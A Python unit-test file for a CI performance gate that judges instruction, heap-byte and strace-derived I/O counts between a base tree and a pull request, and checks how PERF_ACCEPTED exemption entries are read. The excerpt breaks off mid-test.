#!/usr/bin/env python3
"""tools/perf_gate.py: the gate's judgement on results of its own making --
a synthetic +1% fails, an entry the pull request adds lets it through, one
the base holds already does not, a median holds a seed's step, an
allocation's cost moving with the heap passes where an allocation more
fails, a +1% in heap bytes fails as the figure's does, a workload the base
had and this tree dropped or the base did not run fails, a holdout pair is
as expected only when exactly the workloads it names fail, by the metrics
it names -- one marked `?` failing or not --, a workload its base cannot
run held to nothing only when named with its error's words and run in full
by this tree -- the reading of a profile's calls into the allocator, of a
run's heap tally, of the base's workloads, of PERF_ACCEPTED as data, never
run; which changes are counted, and the gate's own files a change edits,
the workflow read as YAML reads it (its comments aside, never a scalar's
`#` or blank line; its lines ended where YAML's end, and every edit of one
holding a character Python reads as a break or a space and YAML does not
named) and named wherever it reaches the gate's jobs, the paths a change
touches read as git stores them, never quoted; the I/O
counts -- one fsync more a write fails, an entry the pull request
adds lets it through, one the base holds does not, a drop fails as a rise
does, a sync swapped for another call fails by its call, a workload only
this tree has is reported, runs that differ fail -- and their reading off
captured and typed `strace -f` traces (tools/perf_gate_traces/), an answer
where it began and the rest where they returned, what the trace cannot see
refused; the workflow's choice of checker held to
`io_checker`, and its two sets of results kept apart; what each index
holds in memory -- an index grown 5% fails naming it and the figure, 2%
under passes, an entry naming it lets it through and one naming another
does not, runs that differ fail, results holding none where the base's
program lists fixtures fail -- the program's lines read, off a build of
its own whose allocator alone keeps the live count; then the
committed list, the arm64 leg's jobs and the holdout's matrix, its
controls and verdicts.

    python3 tools/test_perf_gate.py
"""

import contextlib
import importlib.util
import inspect
import io
import json
import math
import os
import re
import shutil
import subprocess
import tempfile
import textwrap
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("perf_gate", os.path.join(HERE, "perf_gate.py"))
gate = importlib.util.module_from_spec(spec)
spec.loader.exec_module(gate)

BASE = 2_000_000
REASON = "the keyed write's row now holds its request's digest, measured by make perf-gate"


def results(**deltas):
    """Results of workloads `a` and `b` (and those named), each side five
    runs around BASE, the head's moved by its delta, a fraction."""
    workloads = {}
    for name in sorted({"a", "b", *deltas}):
        d = deltas.get(name, 0.0)
        base = [BASE - 81, BASE, BASE, BASE + 81, BASE + 81]
        head = [round(x * (1 + d)) for x in base]
        workloads[name] = {"ops": 1_000, "base": base, "head": head}
    return {"metric": "instructions", "tool": "callgrind", "runs": 5, "workloads": workloads}


def entry(workload="a", most="+1.5%", reason=REASON):
    return {"workload": workload, "most": most, "reason": reason}


def verdicts(res, entries=()):
    rows, failed = gate.judge(res, list(entries))
    return {r[0]: r[5] for r in rows}, failed


class Gate(unittest.TestCase):
    def test_a_synthetic_one_percent_fails(self):
        v, failed = verdicts(results(a=0.01))
        self.assertTrue(failed)
        self.assertTrue(v["a"].startswith("FAILED"), v)
        self.assertEqual(v["b"], "ok")

    def test_an_entry_the_pull_request_adds_lets_it_through(self):
        v, failed = verdicts(results(a=0.01), [entry()])
        self.assertFalse(failed, v)
        self.assertTrue(v["a"].startswith("accepted"), v)

    def test_an_entry_lets_through_its_workload_alone(self):
        v, failed = verdicts(results(a=0.01, b=0.01), [entry("a")])
        self.assertTrue(failed)
        self.assertTrue(v["a"].startswith("accepted"))
        self.assertTrue(v["b"].startswith("FAILED"))

    def test_an_entry_lets_through_no_more_than_its_most(self):
        v, failed = verdicts(results(a=0.02), [entry(most="+1.5%")])
        self.assertTrue(failed)
        self.assertIn("past its PERF_ACCEPTED entry", v["a"])

    def test_under_the_threshold_passes(self):
        v, failed = verdicts(results(a=0.0099))
        self.assertFalse(failed, v)
        self.assertEqual(v["a"], "ok")

    def test_a_gain_passes(self):
        _, failed = verdicts(results(a=-0.05))
        self.assertFalse(failed)

    def test_the_median_holds_a_seeds_step(self):
        # One run in five a seed's step of 81 instructions an op above the
        # rest -- 4% of the loop here -- and the head no slower: the median
        # takes the commoner count, where a mean would fail it.
        res = results()
        w = res["workloads"]["a"]
        w["base"] = [BASE] * 5
        w["head"] = [BASE] * 4 + [BASE + 81 * w["ops"]]
        _, failed = verdicts(res)
        self.assertFalse(failed)

    def test_too_few_runs_fail(self):
        res = results()
        res["workloads"]["a"]["head"] = res["workloads"]["a"]["head"][:3]
        v, failed = verdicts(res)
        self.assertTrue(failed)
        self.assertIn("runs", v["a"])

    def test_a_new_workload_is_held_to_nothing(self):
        res = results(c=0.5)
        res["workloads"]["c"]["base"] = []
        v, failed = verdicts(res)
        self.assertFalse(failed)
        self.assertTrue(v["c"].startswith("new"))

    def test_an_entry_naming_no_workload_is_refused(self):
        with self.assertRaises(ValueError):
            gate.judge(results(), [entry("nothing")])

    def test_results_of_another_metric_are_refused(self):
        res = results()
        res["metric"] = "fsyncs"
        with self.assertRaises(ValueError):
            gate.judge(res, [])


def allocating(res, name, base, head):
    """Workload `name` of `res` given each side's runs as (total, calls,
    instructions a call): `calls` mallocs and as many frees a run, each at
    that price inside the allocator."""
    w = res["workloads"][name]
    w["allocator"] = {}
    for side, runs in (("base", base), ("head", head)):
        w[side] = sorted(t for t, _, _ in runs)
        w["allocator"][side] = [[t, 2 * c * p, 2 * c] for t, c, p in runs]
    return res


def row(res, name):
    rows, _ = gate.judge(res, [])
    return {r[0]: r for r in rows}[name]


class Allocator(unittest.TestCase):
    """The allocator's instructions counted as its calls at the base's cost
    a call: a row's delta (4) is judged, its plain count's (6) shown beside
    it."""

    BASE_RUNS = [(BASE, 1_000, 150)] * 5

    def test_an_allocations_cost_moving_with_the_heap_passes(self):
        # The same calls, each 30 instructions dearer -- a group of musl's
        # made and freed each op where the base's heap kept one -- +3% on
        # the plain count, and the code's own work the same.
        res = allocating(results(), "a", self.BASE_RUNS, [(BASE + 60_000, 1_000, 180)] * 5)
        _, failed = verdicts(res)
        self.assertFalse(failed)
        r = row(res, "a")
        self.assertAlmostEqual(r[4], 0.0)
        self.assertAlmostEqual(r[6], 0.03)

    def test_an_allocation_more_fails_at_the_bases_price(self):
        # A hundred allocations more a run, each run cheaper by the heap's
        # layout (120 a call against 150): -1.8% as counted, +1.5% at the
        # base's price, which is what the code asks more.
        res = allocating(results(), "a", self.BASE_RUNS, [(BASE - 36_000, 1_100, 120)] * 5)
        v, failed = verdicts(res)
        self.assertTrue(failed)
        self.assertTrue(v["a"].startswith("FAILED"), v)
        r = row(res, "a")
        self.assertAlmostEqual(r[4], 0.015)
        self.assertAlmostEqual(r[6], -0.018)

    def test_the_programs_own_code_counts_whatever_the_allocator_paid(self):
        # The calls the same and as dear, and 50 000 instructions more of
        # the program's own: +2.5%, failed.
        res = allocating(results(), "a", self.BASE_RUNS, [(BASE + 50_000, 1_000, 150)] * 5)
        v, failed = verdicts(res)
        self.assertTrue(failed, v)
        self.assertAlmostEqual(row(res, "a")[4], 0.025)

    def test_a_base_that_called_no_allocator_prices_nothing(self):
        res = allocating(results(), "a", [(BASE, 0, 0)] * 5, [(BASE + 10_000, 0, 0)] * 5)
        self.assertAlmostEqual(row(res, "a")[4], 0.005)

    def test_a_gain_in_the_code_passes_whatever_the_allocator_paid(self):
        res = allocating(results(), "a", self.BASE_RUNS, [(BASE + 20_000, 1_000, 200)] * 5)
        r = row(res, "a")
        self.assertLess(r[4], 0)
        self.assertGreater(r[6], 0)

    def test_counts_not_of_the_runs_beside_them_are_refused(self):
        res = allocating(results(), "a", self.BASE_RUNS, self.BASE_RUNS)
        res["workloads"]["a"]["head"] = [BASE + 1] * 5
        with self.assertRaises(ValueError):
            gate.judge(res, [])
        res = allocating(results(), "a", self.BASE_RUNS, self.BASE_RUNS)
        res["workloads"]["a"]["allocator"]["head"][0] = [BASE, 300_000]
        with self.assertRaises(ValueError):
            gate.judge(res, [])

    def test_results_without_the_allocators_counts_are_judged_as_counted(self):
        r = row(results(a=0.01), "a")
        self.assertAlmostEqual(r[4], r[6])


class Entries(unittest.TestCase):
    def test_the_form_of_an_entry(self):
        gate.checked([entry()])
        for bad in (
            [{"workload": "a", "most": "+1.5%"}],
            [dict(entry(), pr=1)],
            [entry(most="1.5%")],
            [entry(most="+0.5%")],
            [entry(most="+1,5%")],
            [entry(reason="faster later")],
            [entry(workload="")],
            entry(),
        ):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                gate.checked(bad)

    def test_an_entry_the_base_holds_lets_nothing_through(self):
        e = entry()
        self.assertEqual(gate.added([e], [e]), [])
        _, failed = verdicts(results(a=0.01), gate.added([e], [e]))
        self.assertTrue(failed)

    def test_an_entry_edited_counts_as_the_pull_requests(self):
        e = entry()
        self.assertEqual(gate.added([dict(e, most="+3%")], [e]), [dict(e, most="+3%")])


def checker(entries, prelude=""):
    """A checker's text holding `entries` as its PERF_ACCEPTED."""
    return f"{prelude}\nTHRESHOLD = 0.01\nPERF_ACCEPTED = {json.dumps(entries)}\n"


class Reading(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)

    def write(self, name, text):
        path = os.path.join(self.dir.name, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        return path

    def test_a_pull_requests_entries_are_read_never_run(self):
        ran = os.path.join(self.dir.name, "ran")
        path = self.write("pr.py", checker([entry()], f"open({ran!r}, 'w').close()\n"))
        self.assertEqual(gate.accepted_in(path), [entry()])
        self.assertFalse(os.path.exists(ran))

    def test_an_entry_that_is_no_literal_is_refused(self):
        path = self.write("pr.py", "PERF_ACCEPTED = list()\n")
        with self.assertRaises(ValueError):
            gate.accepted_in(path)
        with self.assertRaises(ValueError):
            gate.accepted_in(self.write("none.py", "X = []\n"))

    def run_check(self, res, pr_entries, base_entries, more=()):
        path = self.write("results.json", json.dumps(res))
        summary = os.path.join(self.dir.name, "summary.md")
        args = ["check", path, "--accepted-from", self.write("pr.py", checker(pr_entries)), "--summary", summary]
        if base_entries is not None:
            args += ["--accepted-base", self.write("base.py", checker(base_entries))]
        args += list(more)
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            code = gate.main(args)
        with open(summary, encoding="utf-8") as f:
            return code, f.read()

    def test_the_check_fails_a_synthetic_one_percent(self):
        code, summary = self.run_check(results(a=0.01), [], [])
        self.assertEqual(code, 1)
        self.assertIn("| a |", summary)
        self.assertIn("+1.00%", summary)

    def test_the_check_passes_it_under_an_entry_the_pull_request_adds(self):
        code, summary = self.run_check(results(a=0.01), [entry()], [])
        self.assertEqual(code, 0, summary)
        self.assertIn("accepted", summary)

    def test_the_check_fails_it_under_an_entry_the_base_holds(self):
        code, _ = self.run_check(results(a=0.01), [entry()], [entry()])
        self.assertEqual(code, 1)

    def test_the_check_refuses_a_malformed_entry(self):
        code, _ = self.run_check(results(), [entry(most="+0.1%")], [])
        self.assertEqual(code, 1)

    def test_the_check_holds_the_bases_workloads(self):
        program = self.write("base_gate.rs", GATE_RS)
        code, summary = self.run_check(results(), [], [], ["--base-program", program])
        self.assertEqual(code, 1)
        self.assertIn("| gone |", summary)
        self.assertIn("dropped", summary)

    def test_the_check_judges_io_results_by_their_metric(self):
        res = io_results(**{"io-put": fsyncs_of("io.fennec", 4)})
        code, summary = self.run_check(res, [], [])
        self.assertEqual(code, 1)
        self.assertIn("fsyncs an answer", summary)
        code, summary = self.run_check(res, [io_entry()], [])
        self.assertEqual(code, 0, summary)
        self.assertIn("accepted", summary)
        code, _ = self.run_check(res, [io_entry()], [io_entry()])
        self.assertEqual(code, 1)
        program = self.write("base_gate.rs", GATE_RS)
        code, summary = self.run_check(io_results(), [], [], ["--base-program", program])
        self.assertEqual(code, 1)
        self.assertIn("| io-gone |", summary)

    def test_a_missing_results_file_is_a_named_failure(self):
        # A count that failed leaves none: the judge says so, never a
        # traceback.
        summary = os.path.join(self.dir.name, "summary.md")
        missing = os.path.join(self.dir.name, "io.json")
        with contextlib.redirect_stdout(io.StringIO()):
            code = gate.main(["check", missing, "--summary", summary])
        self.assertEqual(code, 1)
        with open(summary, encoding="utf-8") as f:
            text = f.read()
        self.assertIn("refused its input", text)
        self.assertIn(f"no results to judge at {missing}", text)

    def test_the_check_says_which_program_ran(self):
        res = results()
        res["programs"] = "each tree's own"
        _, summary = self.run_check(res, [], [])
        self.assertIn("Each tree ran its own program", summary)


class Counting(unittest.TestCase):
    def test_totals_are_callgrinds_totals_line(self):
        out = textwrap.dedent(
            """\
            # callgrind format
            version: 1
            events: Ir
            fn=(1) main
            1 5
            totals: 1234567
            """
        )
        with tempfile.NamedTemporaryFile("w", suffix=".callgrind", delete=False) as f:
            f.write(out)
        self.addCleanup(os.unlink, f.name)
        self.assertEqual(gate.totals(f.name), 1_234_567)

    def test_a_file_without_totals_is_refused(self):
        with tempfile.NamedTemporaryFile("w", suffix=".callgrind", delete=False) as f:
            f.write("events: Ir\n")
        self.addCleanup(os.unlink, f.name)
        with self.assertRaises(ValueError):
            gate.totals(f.name)

    def test_the_allocators_instructions_are_its_functions_self_cost(self):
        # As the static musl build's profile writes them: names compressed
        # to an id once named, by `cfn=` too; a call's inclusive cost after
        # its `calls=` line, never counted -- callgrind charged a `malloc`
        # there with its caller's work -- and a recursion's level read as
        # its function.
        out = textwrap.dedent(
            """\
            events: Ir
            fn=(1) gate::core_put
            3 40
            cfn=(2) malloc
            calls=3 +5
            * 90000
            fn=(2)
            0 30
            cfn=(3) __libc_malloc_impl
            calls=3 +1
            * 450
            fn=(3)
            0 300
            cfn=(4) alloc_slot
            calls=1 +1
            * 120
            fn=(4)
            0 120
            fn=(5) __libc_free'2
            0 64
            fn=(6) memcpy
            0 500
            fn=(7) <alloc::raw_vec::RawVecInner>::finish_grow
            1 10
            fn=(8) mmap
            0 27
            fn=(9) __syscall_ret
            0 18
            totals: 5000
            """
        )
        with tempfile.NamedTemporaryFile("w", suffix=".callgrind", delete=False) as f:
            f.write(out)
        self.addCleanup(os.unlink, f.name)
        # memcpy, which realloc calls and the program does too, is the
        # program's; the system calls musl makes its groups with are not.
        self.assertEqual(gate.allocator(f.name), 30 + 300 + 120 + 64 + 27 + 18)


def tallied(res, name, base_bytes, head_bytes, calls=(1_000, 1_000)):
    """Workload `name` of `res` given heap tallies: each run of a side asks
    for that many bytes in that many calls."""
    w = res["workloads"][name]
    w["heap"] = {
        side: [{"calls": c, "bytes": b, "zeroed": 0, "grown": 0} for _ in w[side]]
        for side, b, c in (("base", base_bytes, calls[0]), ("head", head_bytes, calls[1]))
    }
    return res


def with_heaps(res, nbytes=500_000):
    """Every workload of `res` tallied the same on both sides."""
    for name in res["workloads"]:
        tallied(res, name, nbytes, nbytes)
    return res


class Bytes(unittest.TestCase):
    """The heap's bytes an op, held to the same 1% as the figure: what an
    allocator call priced at the base's cost hides."""

    def test_a_synthetic_one_percent_more_bytes_fails(self):
        res = tallied(with_heaps(results()), "a", 500_000, 505_000)
        v, failed = verdicts(res)
        self.assertTrue(failed)
        self.assertTrue(v["a"].startswith("FAILED"), v)
        self.assertIn("bytes", v["a"])
        self.assertEqual(v["b"], "ok")

    def test_a_bytes_entry_lets_it_through(self):
        res = tallied(with_heaps(results()), "a", 500_000, 505_000)
        v, failed = verdicts(res, [dict(entry(), metric="bytes")])
        self.assertFalse(failed, v)
        self.assertTrue(v["a"].startswith("accepted"), v)

    def test_an_instructions_entry_lets_no_bytes_through(self):
        res = tallied(with_heaps(results()), "a", 500_000, 505_000)
        _, failed = verdicts(res, [entry()])
        self.assertTrue(failed)

    def test_a_bytes_entry_lets_no_instructions_through(self):
        _, failed = verdicts(with_heaps(results(a=0.01)), [dict(entry(), metric="bytes")])
        self.assertTrue(failed)

    def test_both_fail_together_and_say_so(self):
        res = tallied(with_heaps(results(a=0.02)), "a", 500_000, 510_000)
        v, failed = verdicts(res)
        self.assertTrue(failed)
        self.assertIn("instructions", v["a"])
        self.assertIn("bytes", v["a"])

    def test_the_heaps_layout_moves_neither(self):
        # The heap-shift control's shape: every call 30 instructions dearer
        # inside musl's allocator, +3% as counted, the bytes asked the same.
        res = allocating(results(), "a", Allocator.BASE_RUNS, [(BASE + 60_000, 1_000, 180)] * 5)
        res = tallied(with_heaps(res), "a", 500_000, 500_000)
        v, failed = verdicts(res)
        self.assertFalse(failed, v)
        r = row(res, "a")
        self.assertEqual(r[7]["delta"], 0.0)

    def test_a_side_without_its_tallies_is_refused(self):
        res = with_heaps(results())
        res["workloads"]["a"]["heap"]["head"] = []
        with self.assertRaises(ValueError):
            gate.judge(res, [])

    def test_results_without_tallies_are_judged_by_the_figure(self):
        rows, failed = gate.judge(results(), [])
        self.assertFalse(failed)
        self.assertTrue(all(r[7] is None for r in rows))

    def test_bytes_where_the_base_asked_none_fail(self):
        res = tallied(with_heaps(results()), "a", 0, 64)
        v, failed = verdicts(res)
        self.assertTrue(failed, v)
        self.assertEqual(row(res, "a")[7]["delta"], math.inf)

    def test_the_table_shows_calls_and_bytes_an_op(self):
        res = tallied(with_heaps(results()), "a", 500_000, 505_000, calls=(33_000, 34_000))
        rows, _ = gate.judge(res, [])
        text = gate.table(res, rows)
        self.assertIn("calls/op", text)
        self.assertIn("33.0 → 34.0", text)
        self.assertIn("500 → 505", text)
        self.assertIn("+1.00%", text)

    def test_the_programs_heap_line_is_read(self):
        out = "core-put 2000 ops, 2769 ns an op\nheap: calls=64007 bytes=1258000 zeroed=8 grown=230400\n"
        self.assertEqual(
            gate.heap_of(out), {"calls": 64007, "bytes": 1258000, "zeroed": 8, "grown": 230400}
        )
        self.assertIsNone(gate.heap_of("core-put 2000 ops, 2769 ns an op\n"))

    def test_an_entrys_metric_is_one_the_gate_judges(self):
        gate.checked([dict(entry(), metric="bytes"), dict(entry(), metric="instructions")])
        for bad in ("Bytes", "cycles", ""):
            with self.subTest(metric=bad), self.assertRaises(ValueError):
                gate.checked([dict(entry(), metric=bad)])


TRACES = os.path.join(HERE, "perf_gate_traces")


def trace(name):
    with open(os.path.join(TRACES, name), encoding="utf-8") as f:
        return f.read().splitlines()


def counted(counts):
    """What `io_counts` (or a file's share of it) counted that is not
    none, its calls among it: what a test reads, the noughts aside."""
    return {k: v for k, v in counts.items() if v and k != "files"}


class Strace(unittest.TestCase):
    """The I/O counts read off captured `strace -f -y -s 0` traces (in
    tools/perf_gate_traces/): threads interleaved, a call begun
    `<unfinished ...>` and returned `<... resumed>`, writes to a socket and
    a pipe, calls that failed."""

    def test_a_call_resumed_is_joined_to_its_thread_and_counted_where_it_returned(self):
        calls = list(gate.strace_calls(trace("failing-calls.strace")))
        names = [(n, r) for n, _, r, _ in calls]
        # Thread 12's write began after thread 11's, returned before it.
        self.assertEqual(names[:4], [("accept4", 5), ("write", -1), ("write", 100), ("renameat", -1)])
        self.assertIn(("fdatasync", 0), names)
        self.assertEqual(calls[1][1], '7</tmp/fx/data.ro>, ""..., 7')
        self.assertEqual(len(calls), 13)

    def test_failing_calls_are_counted_apart_and_sockets_and_pipes_not_at_all(self):
        # failing_calls.py, the program captured: between its two connections
        # taken, three writes of 100, 101 and 102 bytes to a file, each
        # synced; a write to a file opened for reading (-1 EBADF) and a rename
        # of a name not there (-1 ENOENT); a rename that worked; an fsync of a
        # pipe (-1 EINVAL) and a write to a socket, which are no file's. The
        # socket's write came while the first fdatasync was still in flight:
        # its 100 bytes were not durable at that answer.
        counts, taken = gate.io_counts(trace("failing-calls.strace"), "/tmp/fx", start=1, end=2)
        self.assertEqual(taken, 2)
        self.assertEqual(counted(counts), {"fsyncs": 3, "renames": 1, "writes": 3, "written": 303, "unsynced": 100,
                                           "failed": 2})
        self.assertEqual(counted(counts["files"]["data"]),
                         {"writes": 3, "written": 303, "unsynced": 100, "fsyncs": 3, "fsync_calls": {"fdatasync": 3}})
        self.assertEqual(counts["files"]["data.kept"]["renames"], 1)
        # Each failure by its call and its file.
        self.assertEqual(counts["files"]["data.ro"]["failed_calls"], {"write": 1})
        self.assertEqual(counts["files"]["renamed"]["failed_calls"], {"renameat": 1})

    def test_nothing_outside_the_stretch_counts(self):
        counts, taken = gate.io_counts(trace("failing-calls.strace"), "/tmp/fx", start=2, end=3)
        self.assertEqual(taken, 2)
        self.assertEqual(counted(counts), {})

    def test_a_servers_compact_is_counted_between_its_second_and_third_connection(self):
        # fennec-server under `perf_gate.py io-measure`, workload io-compact:
        # the open's lock file made and truncated, the database made and its
        # magic written, a log left over unlinked (ENOENT), the setup's
        # batches, the log made, all outside; inside, the side file made and
        # truncated (O_CREAT|O_TRUNC), the image written into it (5 writes, 3
        # fdatasyncs, two of them back to back), the old file synced, the log
        # unlinked, the directory synced around the rename, the new file
        # opened again (no flag that makes or cuts it); /proc's and /sys'
        # opens no file's. The answers' writev to sockets, the fcntls, the
        # start-up's ioctl of stdin and the log lines to the stderr pipe,
        # interleaved from five threads, are no file's either; and the
        # compact's answer finds every byte it wrote durable.
        d = "/tmp/perf-gate-io-k8txs89e/io-compact.pk5eaahg"
        counts, taken = gate.io_counts(trace("io-compact.strace"), d)
        self.assertEqual(taken, 3)
        self.assertEqual(counted(counts), {"fsyncs": 6, "renames": 1, "writes": 5, "written": 2_139_997,
                                           "creates": 1, "truncates": 1, "unlinks": 1})
        self.assertEqual(counted(counts["files"]["io.fennec.beside"]), {
            "writes": 5, "written": 2_139_997, "fsyncs": 3, "fsync_calls": {"fdatasync": 3},
            "creates": 1, "truncates": 1,
        })
        self.assertEqual(counted(counts["files"]["io.fennec"]),
                         {"fsyncs": 1, "renames": 1, "fsync_calls": {"fdatasync": 1}})
        self.assertEqual(counted(counts["files"]["io.fennec.sync"]), {"unlinks": 1})
        self.assertEqual(counts["files"]["."]["fsync_calls"], {"fsync": 2})

    def test_a_servers_spill_is_two_writes_and_one_fsync(self):
        # io-spill: the spill record and the land written straight into the
        # file, and one fdatasync of it; the setup's log, made at its first
        # sync, and the shutdown's fdatasync and the log's unlink after the
        # third connection, outside, and the process's exit inside an accept4
        # (`= ?`), which takes no connection. Synced before its answer:
        # nothing unsynced.
        d = "/tmp/perf-gate-io-k8txs89e/io-spill.v_jbznvn"
        counts, taken = gate.io_counts(trace("io-spill.strace"), d)
        self.assertEqual(taken, 3)
        self.assertEqual(counted(counts), {"fsyncs": 1, "writes": 2, "written": 16_785_520 + 1_234_392})
        self.assertEqual(list(counts["files"]), ["io.fennec"])

    def test_a_servers_batch_answers_the_logs_record_durable_and_the_files_not(self):
        # io-batch: the block's 23 883 bytes written into the file and, with
        # the log's header, into the log, the log synced, then the answer.
        # The log's record is durable when the client hears; the file's is
        # not, by design -- the log holds it (durability.md#the-sync-log) --
        # and is counted, each byte once, as the base's own.
        d = "/tmp/perf-gate-io-k8txs89e/io-batch.lcotepa4"
        counts, taken = gate.io_counts(trace("io-batch.strace"), d)
        self.assertEqual(taken, 3)
        self.assertEqual(counted(counts), {"fsyncs": 1, "writes": 3, "written": 47_862, "unsynced": 23_883})
        self.assertEqual(counted(counts["files"]["io.fennec"]), {"writes": 1, "written": 23_883, "unsynced": 23_883})
        self.assertEqual(counted(counts["files"]["io.fennec.sync"]),
                         {"writes": 2, "written": 64 + 23_915, "fsyncs": 1, "fsync_calls": {"fdatasync": 1}})
        # Its log synced before the record was written, then answered: the
        # sync-before-write build's own move, every other count the same.
        lines = trace("io-batch.strace")
        at = next(i for i, line in enumerate(lines) if "23915, 4096) = 23915" in line)
        swapped = lines[:at] + [lines[at + 1], lines[at]] + lines[at + 2:]
        moved, _ = gate.io_counts(swapped, d)
        self.assertEqual(moved["files"]["io.fennec.sync"]["unsynced"], 23_915)
        self.assertEqual({k: v for k, v in counted(moved).items() if k != "unsynced"},
                         {k: v for k, v in counted(counts).items() if k != "unsynced"})

    def test_the_forms_no_capture_holds_are_counted_by_what_they_are(self):
        # hand-written.strace, typed as strace 6 prints: x86_64's rename(;
        # copy_file_range's and splice's second descriptor, sendfile's first,
        # a socket's and a pipe's passed over; fallocate a write call of no
        # bytes; msync with MS_SYNC the mapped file's fsync and without it a
        # writeback, sync every file's, syncfs its file system's,
        # sync_file_range a writeback of the file it names; the files an
        # open made and truncated, ftruncate, a link and three unlinks, one
        # failing, a directory made; an open with no such flag, an fcntl and
        # a pwritev2 that make nothing durable, passed over or counted as
        # the write they are; a file unlinked since it was opened by its
        # name and ` (deleted)`. The sendfile to a socket is an answer: the
        # 300 bytes written to `dst` before it were not durable then.
        lines = trace("hand-written.strace")
        self.assertTrue(lines[0].startswith("# Hand-written, not captured"))
        counts, taken = gate.io_counts(lines, "/tmp/hw")
        self.assertEqual(taken, 3)
        self.assertEqual(counted(counts), {
            "fsyncs": 4, "writebacks": 2, "renames": 1, "writes": 6, "written": 376, "unsynced": 300, "failed": 1,
            "creates": 3, "truncates": 3, "links": 1, "unlinks": 3,
        })
        files = {f: counted(c) for f, c in counts["files"].items()}
        self.assertEqual(files, {
            "data": {"renames": 1},
            "dst": {"writes": 4, "written": 350, "unsynced": 300, "writebacks": 1,
                    "writeback_calls": {"sync_file_range": 1}},
            "old (deleted)": {"writes": 1, "written": 10, "fsyncs": 1, "fsync_calls": {"fdatasync": 1}},
            "(mapped)": {"fsyncs": 1, "fsync_calls": {"msync": 1}, "writebacks": 1, "writeback_calls": {"msync": 1}},
            "(every file)": {"fsyncs": 1, "fsync_calls": {"sync": 1}},
            "(file system)": {"fsyncs": 1, "fsync_calls": {"syncfs": 1}},
            "made": {"creates": 1, "truncates": 2, "writes": 1, "written": 16},
            "c": {"creates": 1, "truncates": 1, "unlinks": 1},
            "made.link": {"links": 1, "unlinks": 1},
            "sub": {"creates": 1, "unlinks": 1},
            "gone": {"failed": 1, "failed_calls": {"unlinkat": 1}},
        })

    def test_a_server_that_sets_up_io_uring_is_refused_wherever_it_did(self):
        # Its ring's writes are no call of the trace: refused, before the
        # stretch as in it, and named for the gate to learn. So is Linux
        # AIO's context.
        ring = (
            "39    io_uring_setup(8, {flags=0, sq_thread_cpu=0, sq_thread_idle=0, sq_entries=8, cq_entries=16, "
            "features=IORING_FEAT_SINGLE_MMAP|IORING_FEAT_NODROP, sq_off={head=0, tail=64}, "
            "cq_off={head=128, tail=192}}) = 12<anon_inode:[io_uring]>"
        )
        aio = "39    io_setup(128, [0xffff9a2c0000]) = 0"
        lines = trace("hand-written.strace")
        first = next(i for i, line in enumerate(lines) if line.startswith("40    accept4("))
        for call, line in (("io_uring_setup", ring), ("io_setup", aio)):
            for at in (first, len(lines) - 1):
                with self.subTest(call=call, at=at), self.assertRaises(RuntimeError) as e:
                    gate.io_counts(lines[:at] + [line] + lines[at:], "/tmp/hw")
                self.assertIn(call, str(e.exception))
                self.assertIn("must learn it", str(e.exception))
            # One the kernel refused set nothing up.
            refused = line.split(" = ")[0] + " = -1 ENOSYS (Function not implemented)"
            counts, _ = gate.io_counts(lines[:first] + [refused] + lines[first:], "/tmp/hw")
            self.assertEqual(counts["fsyncs"], 4)

    def test_a_flag_that_makes_each_write_durable_or_direct_is_refused(self):
        # The same calls, every write a device flush or past the page cache:
        # refused wherever it took on a file of the data directory, before
        # the stretch -- the database opened so at the start -- as in it,
        # naming the call, the file and the flag.
        lines = trace("hand-written.strace")
        first = next(i for i, line in enumerate(lines) if line.startswith("40    accept4("))
        stretch = next(i for i, line in enumerate(lines) if line.startswith("41    rename("))
        for call, line, flag in (
            ("openat", 'openat(AT_FDCWD</tmp/hw>, "data", O_RDWR|O_CREAT|O_CLOEXEC|O_DSYNC, 0644) = 4</tmp/hw/data>',
             "O_DSYNC"),
            ("open", 'open("/tmp/hw/data", O_RDWR|O_SYNC|O_CLOEXEC) = 4</tmp/hw/data>', "O_SYNC"),
            ("openat2", 'openat2(AT_FDCWD</tmp/hw>, "data", {flags=O_RDWR|O_DIRECT|O_CLOEXEC, mode=0644, '
             'resolve=0}, 24) = 4</tmp/hw/data>', "O_DIRECT"),
            ("fcntl", "fcntl(4</tmp/hw/data>, F_SETFL, O_RDWR|O_DIRECT) = 0", "O_DIRECT"),
            ("pwritev2", 'pwritev2(4</tmp/hw/data>, [{iov_base=""..., iov_len=16}], 1, 0, RWF_DSYNC) = 16',
             "RWF_DSYNC"),
            ("pwritev2", 'pwritev2(4</tmp/hw/data>, [{iov_base=""..., iov_len=16}], 1, 0, RWF_SYNC) = 16',
             "RWF_SYNC"),
        ):
            for at in (first, stretch):
                with self.subTest(call=call, flag=flag, at=at), self.assertRaises(RuntimeError) as e:
                    gate.io_counts(lines[:at] + ["41    " + line] + lines[at:], "/tmp/hw")
                self.assertIn(f"{call} of /tmp/hw/data with {flag}", str(e.exception))
                self.assertIn("cannot judge", str(e.exception))
        # One that failed took nothing; one of a file outside the data
        # directory, before the stretch, is no file the run counts; a flag's
        # name in a path is no flag.
        for line in (
            'openat(AT_FDCWD</tmp/hw>, "data", O_RDWR|O_DIRECT, 0644) = -1 EINVAL (Invalid argument)',
            'openat(AT_FDCWD</etc>, "x", O_RDONLY|O_DIRECT) = 4</etc/x>',
            'openat(AT_FDCWD</tmp/hw>, "O_DSYNC", O_RDONLY|O_CLOEXEC) = 4</tmp/hw/O_DSYNC>',
            "fcntl(4</tmp/hw/data>, F_GETFL) = 0x4002 (flags O_RDWR|O_DIRECT)",
        ):
            with self.subTest(line=line):
                counts, _ = gate.io_counts(lines[:first] + ["41    " + line] + lines[first:], "/tmp/hw")
                self.assertEqual(counts["fsyncs"], 4)

    def test_a_count_of_a_file_outside_the_data_directory_fails_the_run(self):
        # Every file is named within the data directory, or one the trace
        # names otherwise -- a link on the way to it -- would put every file
        # outside it on both sides, and nothing would be judged file by file.
        lines = trace("hand-written.strace")
        stretch = next(i for i, line in enumerate(lines) if line.startswith("41    rename("))
        for line in ('write(15</tmp/elsewhere/x>, ""..., 4) = 4', "fdatasync(15</tmp/elsewhere/x>) = 0",
                     'unlink("/tmp/elsewhere/x") = 0', 'rename("/tmp/hw/a", "/tmp/elsewhere/b") = 0'):
